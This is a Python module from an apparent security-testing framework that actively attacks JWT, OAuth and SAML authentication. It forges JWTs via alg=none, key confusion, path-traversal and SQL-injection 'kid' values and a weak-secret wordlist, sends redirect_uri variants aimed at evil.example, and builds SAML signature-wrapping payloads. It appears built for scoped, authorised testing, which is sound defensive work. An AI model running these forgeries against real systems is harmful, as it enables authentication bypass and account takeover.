"""
Auth Attack Engine - Active JWT, OAuth and SAML attack testing.

Unlike the passive jwt-oauth-oidc scanner module (siorf/scanner_modules,
which only decodes and reviews configuration), this engine actively
attacks a target's authentication layer: forging/mutating tokens and
replaying them against the target to see whether the target actually
accepts what it should reject. Every active variant only fires against a
sample token/assertion the caller supplies for this target's own scan
config - this tests how the target validates auth artifacts it issued,
it does not attempt to derive or steal tokens belonging to other users.
"""

import base64
import hashlib
import hmac
import json
import re
import secrets
from typing import Any, Dict, List, Optional
from urllib.parse import urlparse, urlencode

from siorf.utils.logger import Logger
from siorf.utils.http_client import HTTPClient, HTTPResponse


def _b64url_decode(segment: str) -> bytes:
    padding = "=" * (-len(segment) % 4)
    return base64.urlsafe_b64decode(segment + padding)


def _b64url_encode(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode("ascii")


class AuthAttackEngine:
    """
    Active attack engine for JWT, OAuth and SAML authentication layers.

    Zero hardcoded wordlists beyond a small bounded local weak-secret list
    (air-gapped - no external wordlist fetch); every attack requires a
    caller-supplied sample token/assertion rather than guessing field
    shapes, matching the scan-config-driven convention other attack
    engines in this module use for target-specific inputs.
    """

    _WEAK_SECRETS = [
        "secret", "password", "changeme", "your-256-bit-secret",
        "jwt_secret", "jwtsecret", "key", "12345678", "test", "development",
    ]

    def __init__(self, config: Optional[Dict[str, Any]] = None):
        self.config = config or {}
        self.logger = Logger.get_logger(__name__)
        self.http_client = HTTPClient(config=self.config.get("http", {}))

        from siorf.core.attack_engine_base import AttackEngineBase
        self.base = AttackEngineBase(config=config)

    async def cleanup(self) -> None:
        await self.http_client.close()

    async def close(self) -> None:
        await self.cleanup()

    # ─────────────────────────── JWT ───────────────────────────

    async def test_jwt(
        self,
        endpoint: str,
        sample_token: str,
        session_id: Optional[str] = None,
    ) -> List[Dict[str, Any]]:
        """
        Actively attack a target's JWT validation using a sample token
        issued for this scan's own session. Replays forged variants against
        `endpoint` and compares acceptance against a baseline (the
        unmodified sample_token), the same accept/reject comparison
        approach CSRFEngine uses.
        """
        is_valid, reason = await self.base.validate_scope(endpoint)
        if not is_valid:
            self.logger.warning(f"Out of scope: {reason}")
            return []

        parsed = self._parse_jwt(sample_token)
        if parsed is None:
            self.logger.debug("test_jwt: sample_token is not a well-formed JWT (header.payload.signature)")
            return []
        header, payload, signature_b64 = parsed

        baseline = await self._probe_with_token(endpoint, sample_token, session_id)
        if baseline is None or baseline.status_code >= 400:
            # Can't establish a meaningful baseline (unauthenticated
            # requests to this endpoint already fail) - nothing to compare
            # forged tokens against.
            return []

        findings: List[Dict[str, Any]] = []

        none_finding = await self._test_jwt_none_algorithm(endpoint, header, payload, baseline, session_id)
        if none_finding:
            findings.append(none_finding)

        confusion_finding = await self._test_jwt_alg_confusion(endpoint, header, payload, baseline, session_id)
        if confusion_finding:
            findings.append(confusion_finding)

        kid_finding = await self._test_jwt_kid_injection(endpoint, header, payload, signature_b64, baseline, session_id)
        if kid_finding:
            findings.append(kid_finding)

        secret_finding = await self._test_jwt_weak_secret(endpoint, header, payload, baseline, session_id)
        if secret_finding:
            findings.append(secret_finding)

        return findings

    def _parse_jwt(self, token: str) -> Optional[tuple]:
        parts = token.strip().split(".")
        if len(parts) != 3:
            return None
        try:
            header = json.loads(_b64url_decode(parts[0]))
            payload = json.loads(_b64url_decode(parts[1]))
        except (ValueError, json.JSONDecodeError):
            return None
        if not isinstance(header, dict) or not isinstance(payload, dict):
            return None
        return header, payload, parts[2]

    async def _probe_with_token(
        self, endpoint: str, token: str, session_id: Optional[str]
    ) -> Optional[HTTPResponse]:
        try:
            return await self.http_client.get(
                endpoint,
                headers={"Authorization": f"Bearer {token}"},
                session_id=session_id,
            )
        except Exception as exc:  # noqa: BLE001
            self.logger.debug(f"JWT probe request failed: {exc}")
            return None

    def _accepted_like_baseline(self, baseline: HTTPResponse, test: HTTPResponse) -> bool:
        return test.status_code == baseline.status_code and test.status_code < 400

    async def _test_jwt_none_algorithm(
        self, endpoint: str, header: Dict[str, Any], payload: Dict[str, Any],
        baseline: HTTPResponse, session_id: Optional[str],
    ) -> Optional[Dict[str, Any]]:
        """alg=none bypass: strip the signature and set alg to 'none'."""
        forged_header = dict(header)
        forged_header["alg"] = "none"
        forged_token = f"{_b64url_encode(json.dumps(forged_header).encode())}." \
                       f"{_b64url_encode(json.dumps(payload).encode())}."

        response = await self._probe_with_token(endpoint, forged_token, session_id)
        if response is None:
            return None
        if self._accepted_like_baseline(baseline, response):
            return {
                "vulnerability": "jwt_none_algorithm_bypass",
                "endpoint": endpoint,
                "confidence": 0.9,
                "severity": "critical",
                "evidence": {
                    "technique": "alg_none",
                    "forged_token": forged_token,
                    "baseline_status": baseline.status_code,
                    "forged_status": response.status_code,
                    "description": "The target accepted a JWT with alg=none and no signature, "
                                   "meaning any claim in the token can be forged without knowing "
                                   "the signing key.",
                },
            }
        return None

    async def _test_jwt_alg_confusion(
        self, endpoint: str, header: Dict[str, Any], payload: Dict[str, Any],
        baseline: HTTPResponse, session_id: Optional[str],
    ) -> Optional[Dict[str, Any]]:
        """
        RS256->HS256 confusion: only attempted when the scan config supplies
        a discovered public key (evidence.public_key_pem in the caller's
        scan config, plumbed via self.config) - forging this without a real
        public key would be a guess, not a proof.
        """
        original_alg = str(header.get("alg", "")).upper()
        if original_alg not in ("RS256", "RS384", "RS512"):
            return None

        public_key_pem = self.config.get("jwt_public_key_pem")
        if not public_key_pem:
            return None

        forged_header = dict(header)
        forged_header["alg"] = "HS256"
        signing_input = f"{_b64url_encode(json.dumps(forged_header).encode())}." \
                        f"{_b64url_encode(json.dumps(payload).encode())}"
        signature = hmac.new(public_key_pem.encode(), signing_input.encode(), hashlib.sha256).digest()
        forged_token = f"{signing_input}.{_b64url_encode(signature)}"

        response = await self._probe_with_token(endpoint, forged_token, session_id)
        if response is None:
            return None
        if self._accepted_like_baseline(baseline, response):
            return {
                "vulnerability": "jwt_algorithm_confusion",
                "endpoint": endpoint,
                "confidence": 0.85,
                "severity": "critical",
                "evidence": {
                    "technique": "rs256_to_hs256_confusion",
                    "forged_token": forged_token,
                    "baseline_status": baseline.status_code,
                    "forged_status": response.status_code,
                    "description": "The target accepted an HS256-signed token where the HMAC key "
                                   "was the RSA public key, meaning an attacker who knows the "
                                   "(often publicly retrievable) public key can forge valid tokens.",
                },
            }
        return None

    async def _test_jwt_kid_injection(
        self, endpoint: str, header: Dict[str, Any], payload: Dict[str, Any], signature_b64: str,
        baseline: HTTPResponse, session_id: Optional[str],
    ) -> Optional[Dict[str, Any]]:
        """
        kid header injection: only meaningful if the token already has a
        kid claim (otherwise there's no key-lookup behavior to probe).
        Probes whether a path-traversal-style kid value changes the
        target's response at all (a behavioral signal that kid is used
        for a filesystem/DB key lookup), rather than claiming a forged
        signature - we don't have the key material to actually forge one.
        """
        if "kid" not in header:
            return None

        probe_kids = ["../../../../dev/null", "' OR '1'='1", "kid_injection_probe"]
        for probe_kid in probe_kids:
            forged_header = dict(header)
            forged_header["kid"] = probe_kid
            forged_token = f"{_b64url_encode(json.dumps(forged_header).encode())}." \
                           f"{_b64url_encode(json.dumps(payload).encode())}.{signature_b64}"

            response = await self._probe_with_token(endpoint, forged_token, session_id)
            if response is None:
                continue
            if response.status_code != baseline.status_code and response.status_code not in (401, 403):
                # A response that differs from both "accepted like baseline" and
                # the expected "signature invalid -> reject" pattern (401/403)
                # suggests the kid value reached application logic (a file read,
                # a DB query) rather than being cleanly rejected as an invalid key ID.
                return {
                    "vulnerability": "jwt_kid_injection_suspected",
                    "endpoint": endpoint,
                    "confidence": 0.5,
                    "severity": "high",
                    "evidence": {
                        "technique": "kid_header_injection",
                        "probe_kid": probe_kid,
                        "baseline_status": baseline.status_code,
                        "probe_status": response.status_code,
                        "description": "An unusual 'kid' header value produced a response that "
                                       "differs from both the expected-accepted and "
                                       "expected-rejected patterns, suggesting the kid value may "
                                       "reach a file/DB key lookup. Manual verification required - "
                                       "this is a behavioral signal, not a confirmed forged signature.",
                    },
                }
        return None

    async def _test_jwt_weak_secret(
        self, endpoint: str, header: Dict[str, Any], payload: Dict[str, Any],
        baseline: HTTPResponse, session_id: Optional[str],
    ) -> Optional[Dict[str, Any]]:
        """HS256/384/512 weak-secret brute force against a small bounded local wordlist."""
        alg = str(header.get("alg", "")).upper()
        digest = {"HS256": hashlib.sha256, "HS384": hashlib.sha384, "HS512": hashlib.sha512}.get(alg)
        if digest is None:
            return None

        signing_input = f"{_b64url_encode(json.dumps(header).encode())}." \
                        f"{_b64url_encode(json.dumps(payload).encode())}"

        for secret_guess in self._WEAK_SECRETS:
            signature = hmac.new(secret_guess.encode(), signing_input.encode(), digest).digest()
            forged_token = f"{signing_input}.{_b64url_encode(signature)}"

            response = await self._probe_with_token(endpoint, forged_token, session_id)
            if response is None:
                continue
            if self._accepted_like_baseline(baseline, response):
                return {
                    "vulnerability": "jwt_weak_signing_secret",
                    "endpoint": endpoint,
                    "confidence": 0.95,
                    "severity": "critical",
                    "evidence": {
                        "technique": "weak_secret_bruteforce",
                        "recovered_secret": secret_guess,
                        "baseline_status": baseline.status_code,
                        "forged_status": response.status_code,
                        "description": f"The target's JWT signing secret was recovered via a bounded "
                                       f"local wordlist check ({len(self._WEAK_SECRETS)} candidates); "
                                       f"an attacker who recovers this secret can forge arbitrary tokens.",
                    },
                }
        return None

    # ─────────────────────────── OAuth ───────────────────────────

    async def test_oauth(
        self,
        authorize_url: str,
        redirect_uri: str,
        session_id: Optional[str] = None,
    ) -> List[Dict[str, Any]]:
        """
        Test an OAuth authorize endpoint for redirect_uri manipulation
        acceptance and missing/weak state-parameter usage.
        """
        is_valid, reason = await self.base.validate_scope(authorize_url)
        if not is_valid:
            self.logger.warning(f"Out of scope: {reason}")
            return []

        findings: List[Dict[str, Any]] = []

        redirect_finding = await self._test_oauth_redirect_uri(authorize_url, redirect_uri, session_id)
        if redirect_finding:
            findings.append(redirect_finding)

        state_finding = await self._test_oauth_state_parameter(authorize_url, redirect_uri, session_id)
        if state_finding:
            findings.append(state_finding)

        return findings

    def _oauth_variants(self, redirect_uri: str) -> List[Dict[str, str]]:
        parsed = urlparse(redirect_uri)
        variants = []
        if parsed.netloc:
            variants.append({"label": "subdomain_prefix", "uri": redirect_uri.replace(
                f"://{parsed.netloc}", f"://evil.{parsed.netloc}", 1)})
            variants.append({"label": "suffix_domain", "uri": redirect_uri.replace(
                f"://{parsed.netloc}", f"://{parsed.netloc}.evil.example", 1)})
        variants.append({"label": "path_traversal", "uri": redirect_uri.rstrip("/") + "/../../evil"})
        variants.append({"label": "open_redirect_chain", "uri": redirect_uri + "?next=https://evil.example"})
        return variants

    async def _test_oauth_redirect_uri(
        self, authorize_url: str, redirect_uri: str, session_id: Optional[str]
    ) -> Optional[Dict[str, Any]]:
        accepted_variants = []
        for variant in self._oauth_variants(redirect_uri):
            params = {
                "client_id": "test",
                "response_type": "code",
                "redirect_uri": variant["uri"],
                "state": secrets.token_urlsafe(16),
            }
            url = f"{authorize_url}?{urlencode(params)}"
            try:
                response = await self.http_client.get(url, allow_redirects=False, session_id=session_id)
            except Exception as exc:  # noqa: BLE001
                self.logger.debug(f"OAuth redirect_uri probe failed: {exc}")
                continue
            location = response.headers.get("Location") or response.headers.get("location") or ""
            # A 3xx redirect that actually targets the manipulated redirect_uri
            # (rather than an error page) means the target did not validate it
            # against a registered allow-list.
            if 300 <= response.status_code < 400 and variant["uri"].split("?")[0] in location:
                accepted_variants.append(variant["label"])
            elif response.status_code < 400 and variant["uri"] in response.body.decode("utf-8", errors="ignore"):
                accepted_variants.append(variant["label"])

        if accepted_variants:
            return {
                "vulnerability": "oauth_redirect_uri_manipulation",
                "endpoint": authorize_url,
                "confidence": 0.75,
                "severity": "high",
                "evidence": {
                    "technique": "redirect_uri_manipulation",
                    "accepted_variants": accepted_variants,
                    "description": "The OAuth authorize endpoint accepted one or more manipulated "
                                   "redirect_uri values instead of enforcing an exact allow-list "
                                   "match, which can be used to redirect the authorization code or "
                                   "token to an attacker-controlled origin.",
                },
            }
        return None

    async def _test_oauth_state_parameter(
        self, authorize_url: str, redirect_uri: str, session_id: Optional[str]
    ) -> Optional[Dict[str, Any]]:
        """Request without a state parameter at all; if accepted, CSRF on the OAuth flow is possible."""
        params = {"client_id": "test", "response_type": "code", "redirect_uri": redirect_uri}
        url = f"{authorize_url}?{urlencode(params)}"
        try:
            response = await self.http_client.get(url, allow_redirects=False, session_id=session_id)
        except Exception as exc:  # noqa: BLE001
            self.logger.debug(f"OAuth state-parameter probe failed: {exc}")
            return None

        if response.status_code < 400:
            return {
                "vulnerability": "oauth_missing_state_parameter",
                "endpoint": authorize_url,
                "confidence": 0.6,
                "severity": "medium",
                "evidence": {
                    "technique": "state_parameter_absent",
                    "response_status": response.status_code,
                    "description": "The OAuth authorize endpoint proceeded without a state "
                                   "parameter, which normally protects the flow from CSRF "
                                   "(an attacker tricking a victim into completing an "
                                   "attacker-initiated OAuth flow).",
                },
            }
        return None

    # ─────────────────────────── SAML ───────────────────────────

    async def test_saml(
        self,
        sso_endpoint: str,
        sample_assertion_xml: str,
        session_id: Optional[str] = None,
    ) -> List[Dict[str, Any]]:
        """
        XML signature-wrapping (XSW) mutation of a sample SAML assertion,
        replayed against the SSO endpoint to check whether the mutated
        assertion is still accepted.
        """
        is_valid, reason = await self.base.validate_scope(sso_endpoint)
        if not is_valid:
            self.logger.warning(f"Out of scope: {reason}")
            return []

        if "<Assertion" not in sample_assertion_xml and "<saml:Assertion" not in sample_assertion_xml:
            self.logger.debug("test_saml: sample_assertion_xml does not contain a recognizable <Assertion> element")
            return []

        baseline_response = await self._probe_with_saml(sso_endpoint, sample_assertion_xml, session_id)
        if baseline_response is None or baseline_response.status_code >= 400:
            return []

        findings: List[Dict[str, Any]] = []
        for wrapped_xml, technique in self._xsw_variants(sample_assertion_xml):
            response = await self._probe_with_saml(sso_endpoint, wrapped_xml, session_id)
            if response is None:
                continue
            if self._accepted_like_baseline(baseline_response, response):
                findings.append({
                    "vulnerability": "saml_xml_signature_wrapping",
                    "endpoint": sso_endpoint,
                    "confidence": 0.8,
                    "severity": "critical",
                    "evidence": {
                        "technique": technique,
                        "baseline_status": baseline_response.status_code,
                        "wrapped_status": response.status_code,
                        "description": f"The SSO endpoint accepted a {technique} signature-wrapped "
                                       f"assertion, meaning the target may be validating a signature "
                                       f"against one Assertion element while processing the identity "
                                       f"claims of a different, attacker-inserted one.",
                    },
                })
                break  # one confirmed acceptance is enough evidence; stop probing further variants
        return findings

    def _xsw_variants(self, assertion_xml: str) -> List[tuple]:
        """
        Classic XSW1/XSW2-style structural mutations: duplicate the
        Assertion element and relocate/wrap it so a naive validator that
        finds "an" Assertion to check the signature against, and a separate
        pass that finds "an" Assertion to read claims from, can disagree
        about which one that is.
        """
        variants = []

        assertion_match = re.search(r"(<(?:saml:)?Assertion\b.*?</(?:saml:)?Assertion>)", assertion_xml, re.DOTALL)
        if not assertion_match:
            return variants
        assertion_block = assertion_match.group(1)

        # XSW1-style: clone the assertion and wrap the original signed one
        # inside a copy, so a claims-reading pass sees the outer (unsigned)
        # attacker-modifiable copy first.
        cloned = assertion_block.replace('ID="', 'ID="cloned-')
        xsw1 = assertion_xml.replace(assertion_block, cloned + assertion_block, 1)
        variants.append((xsw1, "xsw1_clone_before_original"))

        # XSW2-style: insert a cloned copy as a sibling after the original,
        # rather than nested - a different structural pattern some
        # validators handle inconsistently from the nested case.
        xsw2 = assertion_xml.replace(assertion_block, assertion_block + cloned, 1)
        variants.append((xsw2, "xsw2_clone_after_original"))

        return variants

    async def _probe_with_saml(
        self, sso_endpoint: str, assertion_xml: str, session_id: Optional[str]
    ) -> Optional[HTTPResponse]:
        encoded = base64.b64encode(assertion_xml.encode("utf-8")).decode("ascii")
        try:
            return await self.http_client.post(
                sso_endpoint,
                data={"SAMLResponse": encoded},
                session_id=session_id,
            )
        except Exception as exc:  # noqa: BLE001
            self.logger.debug(f"SAML probe request failed: {exc}")
            return None
